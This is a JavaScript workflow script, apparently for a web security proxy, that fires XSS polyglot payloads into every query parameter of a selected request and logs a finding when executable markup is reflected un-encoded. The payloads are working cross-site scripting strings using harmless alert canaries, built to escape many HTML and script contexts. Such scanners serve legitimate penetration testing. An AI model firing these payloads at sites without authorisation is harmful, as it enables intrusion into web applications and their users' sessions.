/**
 * ============================================================================
 *  ACTIVE WORKFLOW — XSS Variant: Polyglot (multi-context)
 * ============================================================================
 *  WHAT IT DOES
 *    Fires battle-tested polyglot payloads that break out of MANY contexts at
 *    once (HTML, attribute, JS string, URL, title/textarea). One shot to find a
 *    reflection you can then refine per-context. Reports any un-encoded landing.
 *
 *  HOW TO RUN  (ACTIVE — right-click a request)
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("no request"); return; }
  const rid = Math.random().toString(36).slice(2, 8);
  // Canary-tagged polyglots (benign alert). References: PortSwigger / 0xsobky / Jackmasa.
  const polyglots = [
    `jaVasCript:/*-/*\`/*\\\`/*'/*"/**/(/* */oNcliCk=alert(${rid}) )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert(${rid})//>\\x3e`,
    `'">><marquee><img src=x onerror=confirm(${rid})></marquee>"></plaintext\\></|\\><plaintext/onmouseover=prompt(${rid})><script>prompt(${rid})</script>`,
    `">'><svg/onload=alert(${rid})>`,
    `{{${rid}*${rid}}}<script>alert(${rid})</script>`,
  ];
  const bodyStr = (b) => { try { if (b && b.toText) return b.toText(); if (b && b.toRaw) return sdk.asString(b.toRaw()); return b ? sdk.asString(b) : ""; } catch (e) { return ""; } };
  const params = (request.getQuery() || "").split("&").filter(Boolean).map((p) => p.split("=")[0]);
  if (!params.length) { sdk.console.log("Polyglot XSS: no query params."); return; }
  const send = async (name, pl) => {
    const spec = request.toSpec();
    const parts = (request.getQuery() || "").split("&").filter(Boolean);
    let done = false;
    const q = parts.map((p) => { const n = p.split("=")[0]; if (n === name) { done = true; return n + "=" + encodeURIComponent(pl); } return p; });
    if (!done) q.push(name + "=" + encodeURIComponent(pl));
    try { spec.setQuery(q.join("&")); } catch (e) { try { spec.setPath(request.getPath() + "?" + q.join("&")); } catch (e2) {} }
    return sdk.requests.send(spec);
  };
  let hit = false;
  for (const name of params) for (const pl of polyglots) {
    let res; try { res = await send(name, pl); } catch (e) { continue; }
    const body = bodyStr(res.response.getBody());
    // Look for distinctive fragments surviving un-encoded.
    if (body && (body.indexOf("onload=alert(" + rid) !== -1 || body.indexOf("onerror=confirm(" + rid) !== -1 || body.indexOf("<script>alert(" + rid) !== -1 || body.indexOf("onmouseover=prompt(" + rid) !== -1)) {
      hit = true;
      sdk.console.log(`[XSS/polyglot] param "${name}" reflects executable markup.`);
      await sdk.findings.create({ title: `XSS (polyglot hit) — "${name}"`, description: `Parameter "${name}" on ${request.getMethod()} ${request.getPath()} (${request.getHost()}) reflected a polyglot's executable fragment un-encoded. Narrow it to the exact context with the attribute/script-context probers, confirm in a browser. See payloads/xss/.`, reporter: "Active: XSS Polyglot", request: res.request });
      break;
    }
  }
  if (!hit) sdk.console.log("Polyglot XSS: nothing executable reflected. Try payloads/xss/waf-bypass.txt and the DOM-sink scanner.");
}
